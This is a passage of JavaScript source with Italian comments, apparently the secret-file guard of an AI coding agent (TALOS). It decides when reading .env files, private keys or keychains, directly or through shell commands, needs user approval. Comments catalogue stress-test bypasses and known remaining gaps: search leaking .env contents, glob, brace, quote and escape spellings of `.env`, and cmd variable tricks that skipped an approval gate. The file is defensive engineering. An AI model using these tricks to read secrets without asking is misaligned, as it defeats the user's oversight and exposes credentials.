 *   ⇒ La classe si decide sul nome SENZA lo stream: ogni segmento perde ciò che segue il primo `:`, tranne la lettera di un disco
 *   (`C:`). Vale per leggi, elenca, cerca e la shell, che passano tutti da qui: una grammatica sola.
 */
function segmentiDi(normalizzato) {
  return normalizzato.split('/')
    /* ⛔ K1, revisione mia (16/10/2026): `C:.env` è un percorso RELATIVO AL DISCO (il `.env` della cartella corrente di C:) e prima
       della cura chiedeva; tagliare tutto dopo il primo `:` lo riduceva a `C` e non chiedeva più. ⇒ Nel PRIMO segmento la lettera
       del disco si stacca prima, e lo stream si toglie dal resto: `C:.env::$DATA` → `C:`, `.env`. */
    .flatMap((s, i) => {
      const disco = i === 0 ? (/^[A-Za-z]:/u.exec(s)?.[0] ?? '') : '';
      return [disco, s.slice(disco.length).replace(/:.*$/su, '')];
    })
    .filter((s) => s !== '' && s !== '.' && s !== '..');
}

/*
 * ⛔ 14/10/2026, owner (regola unica per desktop e CLI): «I file con .example, .sample o .template si leggono senza chiedere, ma se
 *   dentro c'è qualcosa che sembra una chiave vera, TALOS chiede lo stesso.» Due parti:
 *   1. l'esenzione di esempio vale anche IN MEZZO al nome, prima dell'estensione: `service-account.example.json` finiva in `.json`,
 *      `SERVICE_ACCOUNT` lo prendeva e si chiedeva (il falso positivo dello stress test della CLI 0.5.x);
 *   2. il CONTENUTO di un file esente per nome si guarda (`esempioConUnaChiave` qui sotto): una chiave vera incollata in
 *      `.env.example` passava senza domanda.
 *   `.pub` resta solo in fondo al nome (`id_rsa.pub.bak` non è una chiave pubblica per convenzione), e le cartelle segrete non
 *   cambiano: lì vale solo `esenzioniOvunque`.
 */
const ESENZIONI_DI_ESEMPIO = Object.freeze(['.example', '.sample', '.template', '.dist']);
/* ⛔ REV-ESEMPI-01 (revisione del bugfixer, 14/10/2026): «in mezzo al nome» esentava anche `.env.sample.production`,
   `.env.example.local`, `server.dist.pem`, `id_rsa.template.bak`, che prima erano segreti per nome. Il segno in mezzo vale solo se
   DOPO viene un formato di dati (`service-account.example.json`, `app.sample.yaml`): lì il file è la forma d'esempio di un file di
   configurazione. Dopo un nome di ambiente, una chiave o un ripiego, il file resta quello che il nome dice.
   ⛔ `env` è fra i formati di dati apposta (nota di Nino2): `prod.example.env` è la forma d'esempio di un file `.env`, quindi esente
   per nome — ma il suo CONTENUTO si guarda come per ogni esempio, e una chiave vera dentro fa chiedere lo stesso. Non contraddice
   la riga sopra: lì il segno sta prima di un nome di ambiente (`.env.sample.production`), qui prima del formato. */
const FORMATI_DI_DATI = /^(?:json|jsonc|json5|ya?ml|toml|ini|cfg|conf|config|properties|xml|txt|env)$/u;
function eEsempioPerNome(base) {
  const b = base.toLowerCase();
  if (ESENZIONI_DI_ESEMPIO.some((e) => b.endsWith(e))) return true;
  const inMezzo = /\.(?:example|sample|template|dist)\.([a-z0-9]+)$/u.exec(b);
  return inMezzo !== null && FORMATI_DI_DATI.test(inMezzo[1]);
}
function eEsente(base) {
  return PERCORSI_SEGRETI.esenzioni.some((e) => base.endsWith(e)) || eEsempioPerNome(base);
}
/*
 * ⛔ REV-ESEMPI-04: guardare solo i primi 256 KB lasciava passare una chiave scritta dopo (la lettura vera, con l'offset, la mostra).
 *   Ora il file si guarda INTERO fino a 4 MB; un file d'esempio più grande non si può controllare a buon prezzo, e allora si chiede
 *   (`NON_CONTROLLABILE`): un `.env.example` da 4 MB non è un esempio normale.
 * ⛔ Riserva della stessa revisione (costo): la ricerca rileggeva lo stesso file a ogni pagina, in modo sincrono. L'esito si ricorda
 *   per percorso, dimensione e data di modifica (un file cambiato si riguarda).
 */
export const CONTENUTO_MASSIMO = 4 * 1024 * 1024;
export const NON_CONTROLLABILE = Symbol('non-controllabile');
/* REV-ESEMPI-03: Windows PowerShell 5.1 scrive con `>` in UTF-16LE; un file letto sempre in UTF-8 non mostrava nessuna forma. */
function testoDelFile(b) {
  if (b.length >= 2 && b[0] === 0xFF && b[1] === 0xFE) return b.subarray(2).toString('utf16le');
  if (b.length >= 2 && b[0] === 0xFE && b[1] === 0xFF) {
    const copia = Buffer.from(b.subarray(2, 2 + ((b.length - 2) & ~1)));
    return copia.swap16().toString('utf16le');
  }
  const campione = b.subarray(0, Math.min(b.length, 4096));
  let zeriDispari = 0;
  for (let i = 1; i < campione.length; i += 2) if (campione[i] === 0) zeriDispari += 1;
  if (campione.length >= 4 && zeriDispari * 4 > campione.length) return b.toString('utf16le'); // UTF-16LE senza BOM
  return b.toString('utf8');
}
/* ⛔ Revisione di Nino2 (CLI), 14/10/2026: qui si teneva il TESTO intero del file, non l'esito — con 4 MB per voce e 1.000 voci,
   fino a ~4 GB in memoria per processo (una ricerca in un monorepo con molti `*.example.json`). Ora si ricorda solo l'esito
   (`true`, `false`, `NON_CONTROLLABILE`), e il testo si butta appena guardato. */
const ESITI_RICORDATI_MASSIMI = 1000;
const esitiDegliEsempi = new Map();
/** L'esito di un file d'esempio sul disco: `true` se dentro c'è una forma di chiave, `false` se no, `NON_CONTROLLABILE` se è troppo grande. */
function esitoDalDisco(assoluto) {
  const fd = apriSync(assoluto, 'r');
  try {
    const { size, mtimeMs } = fstatSyncNativa(fd);
    if (size > CONTENUTO_MASSIMO) return NON_CONTROLLABILE;
    const chiave = `${assoluto}|${size}|${mtimeMs}`;
    if (esitiDegliEsempi.has(chiave)) return esitiDegliEsempi.get(chiave);
    const buffer = Buffer.alloc(size);
    let letti = 0;
    while (letti < size) {
      const n = leggiSync(fd, buffer, letti, size - letti, letti);
      if (n === 0) break;
      letti += n;
    }
    const esito = Boolean(formaDiSegretoNelTesto(testoDelFile(buffer.subarray(0, letti))));
    if (esitiDegliEsempi.size >= ESITI_RICORDATI_MASSIMI) esitiDegliEsempi.delete(esitiDegliEsempi.keys().next().value);
    esitiDegliEsempi.set(chiave, esito);
    return esito;
  } finally { chiudiSync(fd); }
}
/** Solo per le prove: che cosa tiene in memoria il ricordo degli esiti (mai testo). */
export const __perLeProve = Object.freeze({ esitiRicordati: () => [...esitiDegliEsempi.values()], dimenticaEsiti: () => esitiDegliEsempi.clear() });
/**
 * Un file ESENTE PER NOME come esempio (`.env.example`, `service-account.example.json`…) che dentro ha la forma di una chiave vera
 * (`forme-di-segreto.mjs`, le forme della CLI)? Allora è un segreto come gli altri, e lo si dice con la sua frase.
 * ⛔ Non legge: un percorso di rete (la lettura stessa manderebbe le credenziali di Windows), un file che non c'è o non si apre, un
 *   percorso relativo senza la cartella della sessione. In tutti questi casi resta il comportamento di prima: niente domanda.
 * @returns {null | {classe:'segreto', percorso:string, contenuto:true}}
 */
function esempioConUnaChiave(pezzo, { cartella, home, leggiTesta, luoghi = null }) {
  const grezzo = String(pezzo ?? '').trim().replace(/^["'`]+/, '').replace(/["'`]+$/, '');
  if (grezzo === '' || eDiRete(grezzo)) return null;
  const normalizzato = conLaHomeEspansa(grezzo, home);
  if (normalizzato === '' || normalizzato.includes('://') || normalizzato.startsWith('//')) return null;
  const segmenti = segmentiDi(normalizzato);
  if (segmenti.length === 0 || !eEsempioPerNome(segmenti[segmenti.length - 1])) return null;
  const assolutoScritto = /^[A-Za-z]:\//u.test(normalizzato) || normalizzato.startsWith('/');
  const conCartella = typeof cartella === 'string' && cartella !== '';
  if (!assolutoScritto && !conCartella) return null;
  if (conCartella && eDiRete(cartella)) return null;
  try {
    /* 12/11/2026, giro 2: su Windows ogni posto in cui il percorso può aprirsi (`postiPossibili`: la sessione, il disco del processo
       come la 0.2.1, i dischi che il comando nomina), e su ognuno si guarda il contenuto. Fuori da Windows la lettura di sempre. */
    const posti = process.platform === 'win32' ? postiPossibili(normalizzato, { cartella: conCartella ? cartella : undefined, luoghi })
      : [assolutoScritto ? risolvi(normalizzato) : risolvi(cartella, normalizzato)];
    for (const assoluto of posti) {
      // le prove passano `leggiTesta` (un testo finto); il disco passa dall'esito ricordato
      let esito;
      /* un posto che non c'è o non si apre non dice niente, e non ferma gli altri (sul primo, come prima: niente domanda) */
      try { esito = typeof leggiTesta === 'function' ? leggiTesta(assoluto) : esitoDalDisco(assoluto); } catch { continue; }
      const conChiave = esito === NON_CONTROLLABILE || esito === true || (typeof esito === 'string' && Boolean(formaDiSegretoNelTesto(esito)));
      if (conChiave) return { classe: 'segreto', percorso: grezzo, contenuto: true };
    }
    return null;
  } catch {
    return null;
  }
}

/** Il NOME finale, da solo, dice che è un segreto? (`.env`, `.env.local`, `prod.env`, `id_rsa`, `*.pem`…) */
function eNomeSegreto(base) {
  const b = base.toLowerCase();
  if (b === '') return false;
  if (eEsente(b)) return false;
  if (b === '.env' || b.startsWith('.env.') || b.endsWith('.env')) return true;
  if (PERCORSI_SEGRETI.nomiFile.includes(b)) return true;
  if (PERCORSI_SEGRETI.prefissiNome.some((p) => b.startsWith(p))) return true;
  if (PERCORSI_SEGRETI.estensioni.some((e) => b.endsWith(e))) return true;
  if (SERVICE_ACCOUNT.test(b)) return true;
  return false;
}
/* La chiave JSON di un account di servizio (Google Cloud la scarica come `<progetto>-<id>.json`, e la si rinomina quasi sempre
   `service-account*.json`): un nome che dice «service account» e finisce in `.json`. */
const SERVICE_ACCOUNT = /service[-_]?account[^/]*\.json$/u;

/** Un solo pezzo di testo (un percorso, o un token di un comando): appartiene alla classe dichiarata? */
function classeDelPezzo(pezzo, home) {
  const normalizzato = conLaHomeEspansa(pezzo, home);
  // Un indirizzo web non è un percorso: `https://x/.well-known/...` non deve chiedere niente.
  if (normalizzato === '' || normalizzato.includes('://')) return null;
  const segmenti = segmentiDi(normalizzato);
  if (segmenti.length === 0) return null;
  const bassi = segmenti.map((s) => s.toLowerCase());
  const pubblicoOvunque = PERCORSI_SEGRETI.esenzioniOvunque.some((e) => bassi[bassi.length - 1].endsWith(e));
  if (!pubblicoOvunque && bassi.some((s) => PERCORSI_SEGRETI.cartelle.includes(s))) return 'segreto';
  for (const [primo, secondo] of PERCORSI_SEGRETI.coppiePortachiavi) {
    for (let i = 0; i + 1 < bassi.length; i += 1) if (bassi[i] === primo && bassi[i + 1] === secondo) return 'portachiavi';
  }
  const base = segmenti[segmenti.length - 1];
  const cartelle = bassi.slice(0, -1);
  for (const [cartella, nomi] of Object.entries(PERCORSI_SEGRETI.fileInCartella)) {
    if (cartelle.includes(cartella) && nomi.includes(base.toLowerCase())) return 'segreto';
  }
  if (eNomeSegreto(base)) return 'segreto';
  if (PERCORSI_SEGRETI.comandiPortachiavi.includes(base.toLowerCase())) return 'portachiavi';
  return null;
}

/**
 * ⛔⛔⛔ F-S-001 (stress test della CLI, 08/10/2026; riprodotto sul desktop dfab19d54) — la RICERCA nei file restituiva il
 *   contenuto di `.env` e delle chiavi private al modello senza chiedere, mentre `leggi` e la shell chiedono: era l'aggiramento.
 *   ⛔ `secrets.json` NON è un nome segreto per `leggi`, quindi nemmeno per la ricerca (Hermes non lo blocca: `file_safety.py:332`).
 *   Owner: «la risposta è sempre quella di Hermes, Claude e Codex». Hermes (`tools/file_tools.py:234` e `:1099-1110`, clone
 *   65ad529) toglie dai risultati della ricerca ogni percorso bloccato in lettura — righe, nomi e conteggi — e dice quanti;
 *   Claude Code applica alla ricerca il controllo di lettura. ⇒ La ricerca chiede a QUESTA funzione, che è la stessa classe
 *   di `leggi` e della shell (`classeDelPezzo`): una grammatica sola, nessuna lista seconda da tenere allineata.
 * @param {string} percorso relativo alla radice del progetto (o assoluto)
 * @returns {boolean}
 */
export function eUnFileSegreto(percorso, { home = homeDiSistema(), cartella, leggiTesta, memoria, discoCorti = DISCO_VERO } = {}) {
  if (typeof percorso !== 'string') return false;
  if (classeDelPezzo(percorso, home) !== null) return true;
  /* 0.2.9: a search started in `SSH~1` gives back `SSH~1\config`: the long name decides, as for a read */
  if (process.platform === 'win32' && SEGMENTO_CORTO.test(percorso)) {
    const disco = memoria ? (memoria.nomiCorti ??= discoConMemoria(discoCorti)) : discoConMemoria(discoCorti);
    const giudica = (nome) => { const classe = classeDelPezzo(nome.percorso, nome.home); return classe === null ? null : { classe, percorso: nome.percorso }; };
    if (segretoDalNomeCorto(percorso, { cartella, home, luoghi: null, disco, giudica, regole: REGOLE_DEI_NOMI_CORTI }) !== null) return true;
  }
  /* R1 (revisione del bugfixer, 16/10 notte): un hard link verso un segreto esce dalla ricerca come il segreto (owner «Cartella + radice + casa») */
  if (segretoDiUnCollegamentoFisico(percorso, { cartella, home, ...(memoria ? { memoria } : {}) }) !== null) return true;
  // 14/10/2026: un file d'esempio con una chiave vera dentro esce dalla ricerca come gli altri (serve la radice per leggerlo)
  return esempioConUnaChiave(percorso, { cartella, home, ...(leggiTesta ? { leggiTesta } : {}) }) !== null;
}

/**
 * I pezzi di un comando di shell che possono essere un percorso. ⛔ Non è un parser di shell e
 * non pretende di esserlo: si spezza su spazi e metacaratteri, perché quello che serve è
 * ACCORGERSI di un nome, non capire il comando. Un percorso fra virgolette CON spazi dentro si
 * spezza — dichiarato: è un innesco, e ciò che gli sfugge resta il comportamento di oggi.
 */
export function pezziDelComando(comando) {
  return String(comando ?? '').split(/[\s;|&<>()`"'=,]+/u).filter(Boolean);
}

/** Gli stessi pezzi di `pezziDelComando`, ciascuno col fatto che sia subito seguito da `(` (una chiamata: `s.key()`). */
function pezziConSeguito(comando) {
  const testo = String(comando ?? '');
  const pezzi = [];
  for (const trovato of testo.matchAll(/[^\s;|&<>()`"'=,]+/gu)) {
    pezzi.push({ pezzo: trovato[0], chiamata: testo[trovato.index + trovato[0].length] === '(' });
  }
  return pezzi;
}

/*
 * ⛔⛔⛔ C-005, terzo giro (08/10/2026) — IL GLOB SUL NOME DI UN SEGRETO.
 *
 * Il difetto (segnalato dal bugfixer del desktop, riprodotto su una bash vera): `cat .e?v`, `cat .en*`, `cat ./.e*v`, `cat .en[v]`,
 * `cat .en{v,}`, `cat cert.p?m` stampano `.env` / `cert.pem` e nessuna domanda partiva, perché `eNomeSegreto` giudica il TESTO del
 * pezzo (`.e?v` non è `.env`) mentre la shell espande il glob DOPO. È la classe che la ricerca di giugno 2026 chiama GuardFall
 * (Cloud Security Alliance / Adversa, 30/06/2026): l'agente ispeziona il testo grezzo, la shell lo trasforma in seguito.
 *
 * La cura rifà il passo che la shell fa dopo: espande le graffe (testo puro, prima di ogni altra cosa, come in bash) e poi il glob
 * `* ? [..]` + extglob sui FILE VERI della cartella di lavoro, e guarda i nomi che combaciano con la stessa grammatica di sempre.
 * Fonti: GNU Bash manual 3.5.1 e 3.5.8 (graffe prima del resto; il punto iniziale va scritto, salvo `dotglob`); PowerShell
 * about_Wildcards (la stella prende anche i file col punto); Codex (clone 24/09/2026: `windows-sandbox-rs/deny_read_resolver.rs`,
 * `linux-sandbox/bwrap.rs`) risolve le regole di blocco con glob (tutti i file `.env` sotto una cartella) SUL DISCO con un tetto di
 * profondità e rifiuta di espandere lo stesso glob dalla radice del disco; Cline (`ClineIgnoreController.validateCommand`) confronta l'argomento come TESTO e ha lo stesso buco;
 * Hermes (`tools/approval.py`) e OpenCode (`tool/shell.ts`) non hanno nessun controllo sui nomi segreti; Goose idem.
 *
 * ⛔ Dichiarato, non nascosto: resta un INNESCO, non un confine. Non vede `$(echo .env)`, `$IFS`, variabili, `eval`, una `cd` prima
 * del glob, i qualificatori di zsh. Il confine vero è il sandbox, non il testo del comando.
 * ⛔ Solo per la SHELL: `leggi`/`elenca` ricevono un percorso letterale che nessuna shell espande.
 * ⛔ Conservativo, mai permissivo: maiuscole e minuscole uguali; la stella prende il file col punto su Windows (cmd e PowerShell lo
 * fanno) e non su un sistema POSIX; un pattern che non si riesce a esplorare (cartella illeggibile, troppe cartelle) CHIEDE.
 */
export const TETTI_GLOB_SEGRETI = Object.freeze({ alternative: 64, cartelle: 1000, nomi: 200_000, millisecondi: 100 });

/* v5 (08/10/2026): ciò che la shell sostituisce senza che il testo lo dica (`${X}`, `$X`, `$(..)`, apici inversi) diventa questo carattere: un jolly
   che combacia con qualunque cosa, ANCHE con il punto iniziale (una variabile può valere `.`). Dall'area d'uso privato di Unicode: nessun nome vero lo contiene. */
const JOLLY = '\uE000';
const eUnGlob = (parola) => /[*?[\uE000]|[@+!]\(/u.test(parola);

/** L'indice della chiusura bilanciata dell'apertura in `testo[da]`, o -1. Una barra rovescia salta il carattere dopo. */
function chiusaBilanciata(testo, da, apre, chiude) {
  let profondita = 0;
  for (let i = da; i < testo.length; i += 1) {
    if (testo[i] === '\\') { i += 1; continue; }
    if (testo[i] === apre) profondita += 1;
    else if (testo[i] === chiude) { profondita -= 1; if (profondita === 0) return i; }
  }
  return -1;
}

/** Il contenuto di `$'..'` come lo decodifica bash (manuale 3.1.2.4): il lettore unico del nucleo (`kernel/apici-ansi-c.mjs`), qui col jolly oltre Unicode. */
function decodificaAnsiC(s) {
  return decodificaAnsiCDelNucleo(s, { fuoriScala: JOLLY });
}

/*
 * ⛔ F2 dei buchi della guardia (revisione di Performance, 03/11/2026 notte, S2): le variabili di cmd non diventavano un jolly, mentre `${f}` sì, e Windows è la
 *   piattaforma principale. `cmd /c "set x=bigli&& node %x%etto-talos.mjs"`, `cmd /v /c "… !x!etto…"` e `node %X%iglietto-talos.mjs` lanciavano il comando dei biglietti
 *   senza carta. Nella lettura di cmd e PowerShell (`variabiliDiCmd`, accesa insieme a `barraDiWindows`) diventano il jolly: `%nome%` (anche `%nome:~0,3%` e
 *   `%nome:a=b%`), `!nome!` (l'espansione ritardata di `cmd /v`), gli argomenti `%1`, `%~dp0`, `%*` e le variabili del `for` nei file batch (`%%i`). Microsoft Learn,
 *   «cmd» (aggiornata il 22/10/2025): `%VariableName%` si sostituisce col valore, `/v:on` abilita `!`. Claude Code 2.1.317 fa la stessa lettura in più
 *   («with cmd's %NAME% variables replaced», `claude.exe` offset 310048877); lui sostituisce i valori dell'ambiente, qui il valore non si sa e vale il jolly.
 * ⛔ `%HOME%` e `%USERPROFILE%` restano scritti: `conLaHomeEspansa` li riconosce come la casa. ⛔ Resta fuori, detto: la variabile del `for` scritta a mano con un `%`
 *   solo (`for %i in (…) do node %i…`), perché `%s`, `%d` e `%Y` dei formati (`date +%Y`, `printf "%s"`) diventerebbero tutti un jolly.
 */
const VARIABILE_DI_CMD = /%(?:[A-Za-z_][^%\s=:]*(?::[^%\s]*)?%|~[A-Za-z]*[0-9*]|[0-9*]|%[A-Za-z])|![A-Za-z_][^!\s=:]*(?::[^!\s]*)?!/uy;
function variabileDiCmd(t, i) {
  VARIABILE_DI_CMD.lastIndex = i;
  const trovata = VARIABILE_DI_CMD.exec(t);
  if (!trovata) return null;
  return { testo: /^%(?:HOME|USERPROFILE)%$/iu.test(trovata[0]) ? trovata[0] : JOLLY, fine: i + trovata[0].length - 1 };
}

/** Il testo fra doppi apici a partire da `da` (dopo l'apice): toglie gli escape che bash toglie lì, `$..` e apici inversi diventano il jolly. */
function dentroDoppie(t, da, { variabiliDiCmd = false } = {}) {
  let fuori = '';
  for (let i = da; i < t.length; i += 1) {
    const c = t[i];
    if (c === '"') return { testo: fuori, fine: i };
    if (variabiliDiCmd && (c === '%' || c === '!')) {
      const variabile = variabileDiCmd(t, i);
      if (variabile) { fuori += variabile.testo; i = variabile.fine; continue; }
    }
    if (c === '\\' && i + 1 < t.length) {
      const n = t[i + 1];
      if (n === '\n') { i += 1; continue; }
      if (n === '\r' && t[i + 2] === '\n') { i += 2; continue; }
      if ('$`"\\'.includes(n)) { fuori += n; i += 1; continue; }
      fuori += c;
      continue;
    }
    if (c === '$') { const r = espansione(t, i); fuori += r.testo; i = r.fine; continue; }
    if (c === '`') { const fine = t.indexOf('`', i + 1); fuori += JOLLY; i = fine === -1 ? t.length : fine; continue; }
    fuori += c;
  }
  return { testo: fuori, fine: t.length };
}

/**
 * Un `$` in `t[i]`: la home resta scritta com'è (`conLaHomeEspansa` la riconosce); ogni altra sostituzione diventa il jolly; `$'..'` si decodifica;
 * `$".."` è una stringa fra doppi apici. Torna il testo e l'indice dell'ultimo carattere consumato.
 */
function espansione(t, i) {
  const n = t[i + 1];
  if (n === "'") {
    let j = i + 2;
    for (; j < t.length && t[j] !== "'"; j += 1) if (t[j] === '\\') j += 1;
    return { testo: decodificaAnsiC(t.slice(i + 2, j)), fine: Math.min(j, t.length) };
  }
  if (n === '"') return dentroDoppie(t, i + 2);
  if (n === '{') {
    const fine = chiusaBilanciata(t, i + 1, '{', '}');
    if (fine === -1) return { testo: JOLLY, fine: t.length };
    return { testo: /^(?:HOME|USERPROFILE)$/u.test(t.slice(i + 2, fine)) ? t.slice(i, fine + 1) : JOLLY, fine };
  }
  if (n === '(') { const fine = chiusaBilanciata(t, i + 1, '(', ')'); return { testo: JOLLY, fine: fine === -1 ? t.length : fine }; }
  const ambiente = /^\$env:([A-Za-z_][A-Za-z0-9_]*)/iu.exec(t.slice(i));
  if (ambiente) return { testo: /^(?:HOME|USERPROFILE)$/iu.test(ambiente[1]) ? ambiente[0] : JOLLY, fine: i + ambiente[0].length - 1 };
  const nome = /^\$([A-Za-z_][A-Za-z0-9_]*)/u.exec(t.slice(i));
  if (nome) return { testo: nome[1] === 'HOME' ? nome[0] : JOLLY, fine: i + nome[0].length - 1 };
  if (n !== undefined && /[0-9@*#?$!-]/u.test(n)) return { testo: JOLLY, fine: i + 1 };
  return { testo: '$', fine: i };
}

/**
 * ⛔ v5 (08/10/2026, segnalazione del bugfixer del desktop, riprodotta su una bash vera): le PAROLE come le vede la shell DOPO la rimozione delle
 * virgolette. `.e""nv`, `.e''nv`, `.e\nv`, `".e"nv`, `.e"n"v`, `".e"'n'v`, `.e$'n'v`, `$'\x2eenv'` sono tutte `.env`; `.e${X}nv` con X vuota pure.
 * Pezzi adiacenti fra apici e senza si uniscono in UNA parola (come Codex, `shell-command/src/bash.rs` «concatenation»); gli apici e gli escape si
 * tolgono (bash, manuale 3.1.2 e 3.5.9); `^` fuori da una classe è l'escape di cmd e si toglie; una sostituzione che il testo non dice diventa il jolly.
 * Una graffa `{a,b}` e un gruppo extglob `@(a|b)` restano UNA parola. Ogni parola porta `chiamata`: subito dopo c'è `(` e finisce con una lettera, come
 * `s.key()` (un metodo, non un file: ticket C-005). Dichiarato: non è un parser di shell; i corpi di heredoc si tolgono prima.
 */
function paroleDellaShell(testo, { barraDiWindows = false, variabiliDiCmd = false } = {}) {
  const t = String(testo ?? '');
  const parole = [];
  let corrente = '';
  let graffe = 0;
  let tonde = 0;
  /* F-P-004c (12/10/2026): ogni parola porta anche il COMANDO del suo segmento (la prima parola dopo `;`, `&`, `|`, `(`, `)` o a capo),
     così chi la giudica sa se quel comando legge i file o stampa soltanto i suoi argomenti. */
  let comando = null;
  /* blocco dopo (S3 della revisione di Performance, 04/11/2026): e il numero del segmento, così chi rilegge il codice di un interprete prende solo le parole del suo
     segmento (`bash -c "echo 0" && bash -c "echo 1"` sono due comandi, non uno dentro l'altro) */
  let segmento = 0;
  const chiudi = (separatore) => {
    if (corrente !== '') {
      if (comando === null) comando = corrente;
      parole.push({ testo: corrente, chiamata: separatore === '(' && /[A-Za-z0-9_]$/u.test(corrente), comando, segmento });
    }
    if (/[;&|()\n]/u.test(separatore)) { comando = null; segmento += 1; }
    corrente = ''; graffe = 0; tonde = 0;
  };
  for (let i = 0; i < t.length; i += 1) {
    const c = t[i];
    if (tonde > 0) {
      if (/\s/u.test(c)) { chiudi(c); continue; }
      corrente += c;
      if (c === '(') tonde += 1; else if (c === ')') tonde -= 1;
      continue;
    }
    if (c === '(' && /[@?*+!]$/u.test(corrente)) { tonde = 1; corrente += c; continue; }
    /* F-P-004 (12/10/2026): nella lettura di cmd e PowerShell `\` è il separatore delle cartelle, non un escape. */
    if (c === '\\' && barraDiWindows) { corrente += '/'; continue; }
    if (c === '\\') {
      const n = t[i + 1];
      if (n === undefined) continue;
      if (n === '\n') { i += 1; continue; }
      if (n === '\r' && t[i + 2] === '\n') { i += 2; continue; }
      corrente += n; i += 1; continue;
    }
    if (c === "'") { const fine = t.indexOf("'", i + 1); if (fine === -1) { corrente += t.slice(i + 1); break; } corrente += t.slice(i + 1, fine); i = fine; continue; }
    if (c === '"') { const r = dentroDoppie(t, i + 1, { variabiliDiCmd }); corrente += r.testo; i = r.fine; continue; }
    if (variabiliDiCmd && (c === '%' || c === '!')) {
      const variabile = variabileDiCmd(t, i);
      if (variabile) { corrente += variabile.testo; i = variabile.fine; continue; }
    }
    if (c === '$') { const r = espansione(t, i); corrente += r.testo; i = r.fine; continue; }
    if (c === '`') { const fine = t.indexOf('`', i + 1); corrente += JOLLY; i = fine === -1 ? t.length : fine; continue; }
    if (c === '^' && !corrente.endsWith('[')) continue;
    if (graffe > 0 && !/[\s;&|<>()]/u.test(c)) {
      corrente += c;
      if (c === '{') graffe += 1; else if (c === '}') graffe -= 1;
      continue;
    }
    if (/[\s;&<>=|()]/u.test(c)) { chiudi(c); continue; }
    if (c === '{') graffe += 1;
    corrente += c;
  }
  chiudi('');
  return parole;
}

/** Il primo `{a,b}` di primo livello con almeno una virgola di primo livello, come lo apre bash; `{x}` senza virgola resta testo. */
function primoGruppoDiGraffe(parola) {
  for (let inizio = parola.indexOf('{'); inizio !== -1; inizio = parola.indexOf('{', inizio + 1)) {
    let profondita = 0;
    const virgole = [];
    for (let i = inizio; i < parola.length; i += 1) {
      const c = parola[i];
      if (c === '{') profondita += 1;
      else if (c === '}') {
        profondita -= 1;
        if (profondita === 0) {
          if (virgole.length === 0) break;
          const tagli = [inizio, ...virgole, i];
          const alternative = [];
          for (let k = 0; k + 1 < tagli.length; k += 1) alternative.push(parola.slice(tagli[k] + 1, tagli[k + 1]));
          return { prima: parola.slice(0, inizio), alternative, dopo: parola.slice(i + 1) };
        }
      } else if (c === ',' && profondita === 1) virgole.push(i);
    }
  }
  return null;
}

/** Le graffe si espandono per prime e senza toccare il disco: `.en{v,}` è `.env` e `.en` per la shell, esista o no il file. */
function espandiGraffe(parola) {
  const daFare = [parola];
  const finiti = [];
  while (daFare.length > 0) {
    const p = daFare.shift();
    const gruppo = primoGruppoDiGraffe(p);
    if (!gruppo) finiti.push(p);
    else for (const a of gruppo.alternative) daFare.push(gruppo.prima + a + gruppo.dopo);
    if (finiti.length + daFare.length > TETTI_GLOB_SEGRETI.alternative) return { parole: finiti, troppe: true };
  }
  return { parole: finiti, troppe: false };
}

/*
 * ⛔ Il buco dei segreti (revisione di Performance, 03/11/2026 notte, S3, c'era già prima di N11): `cat .env` chiedeva, `cat .en{v..v}` e `cat .e{m..o}v` no. Una
 *   sequenza non ha virgole, quindi `espandiGraffe` la lasciava com'era e il nome scritto non era più `.env`. Ma bash la espande per prima, come le graffe a virgola
 *   (manuale, §3.5.1 «Brace Expansion»: `{x..y[..incr]}`, x e y interi o lettere). ⇒ La sequenza si scrive per esteso, come la scrive bash: `.en{v..v}` è `.env`,
 *   `.e{m..o}v` è `.emv`, `.env`, `.eov`. Interi anche negativi, gli zeri davanti allargano tutte le forme (`{01..03}`), il segno del passo non conta: le stesse regole di
 *   `braceSequence` in mvdan/sh (`expand/braces.go:134-200`). Una sequenza scritta male, più lunga del tetto delle alternative o che darebbe `,` `{` `}` `\` o uno spazio
 *   vale il jolly, come in N11: un insieme più largo, mai più stretto.
 * ⛔ Una funzione sola per la guardia dei biglietti e per il controllo dei segreti (`formeDellaParola`): la stessa grammatica, nessuna seconda lista da tenere allineata.
 */
function formeDellaSequenza(dentro) {
  const m = /^(?:(-?\d+)\.\.(-?\d+)|([A-Za-z])\.\.([A-Za-z]))(?:\.\.(-?\d+))?$/u.exec(dentro);
  if (!m) return null;
  const numeri = m[1] !== undefined;
  const da = numeri ? Number(m[1]) : m[3].codePointAt(0);
  const a = numeri ? Number(m[2]) : m[4].codePointAt(0);
  const passo = Math.abs(Number(m[5] ?? 1)) || 1;
  if (!Number.isSafeInteger(da) || !Number.isSafeInteger(a) || !Number.isSafeInteger(passo)) return null;
  if (Math.floor(Math.abs(a - da) / passo) + 1 > TETTI_GLOB_SEGRETI.alternative) return null;
  const larghezza = numeri && (/^-?0\d/u.test(m[1]) || /^-?0\d/u.test(m[2])) ? Math.max(m[1].length, m[2].length) : 0;
  const forme = [];
  const su = da <= a;
  for (let n = da; su ? n <= a : n >= a; n += su ? passo : -passo) {
    const forma = !numeri ? String.fromCodePoint(n) : n < 0 ? `-${String(-n).padStart(larghezza - 1, '0')}` : String(n).padStart(larghezza, '0');
    if (/[,{}\\\s]/u.test(forma)) return null;
    forme.push(forma);
  }
  return forme;
}
/** Ogni `{x..y}` senza graffe dentro, scritta per esteso (`{a,b,c}`, o la sola forma), o il jolly se non si può. */
function conLeSequenzeEspanse(parola, { comeJolly = false } = {}) {
  return parola.replace(/\{([^{}\s]*?\.\.[^{}\s]*?)\}/gu, (_, dentro) => {
    const forme = comeJolly ? null : formeDellaSequenza(dentro);
    if (forme === null) return JOLLY;
    return forme.length === 1 ? forme[0] : `{${forme.join(',')}}`;
  });
}
/**
 * Le forme di UNA parola dopo le graffe, come le fa bash: sequenze e virgole. Se le sequenze scritte per esteso superano il tetto (`{a..z}{a..z}` sono 676 forme) si
 * riprova con le sequenze come jolly, che è la lettura di N11: così `mkdir {a..z}{a..z}` non diventa una carta. `testo` è la parola con le sequenze già trattate.
 */
function formeDellaParola(parola) {
  const esatte = conLeSequenzeEspanse(parola);
  const prima = espandiGraffe(esatte);
  if (!prima.troppe || esatte === parola) return { ...prima, testo: esatte };
  const larghe = conLeSequenzeEspanse(parola, { comeJolly: true });
  return { ...espandiGraffe(larghe), testo: larghe };
}

const CLASSI_POSIX = Object.freeze({
  alpha: 'A-Za-z', digit: '0-9', alnum: 'A-Za-z0-9', upper: 'A-Z', lower: 'a-z', space: '\\s', blank: ' \\t', punct: '!-/:-@\\[-`{-~',
